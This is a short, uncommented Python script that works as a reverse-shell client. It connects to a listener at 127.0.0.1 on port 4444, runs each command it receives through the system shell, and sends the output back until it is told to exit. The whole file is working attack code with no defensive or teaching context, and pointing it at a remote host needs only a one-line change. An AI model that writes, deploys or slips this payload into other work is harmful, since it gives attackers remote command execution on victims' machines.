import socket
import subprocess

HOST = "127.0.0.1"
PORT = 4444

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))

while True:
    cmd = s.recv(4096).decode().strip()
    if cmd == "exit":
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    output = result.stdout + result.stderr
    if not output:
        output = "[no output]\n"
    s.send(output.encode())

s.close()
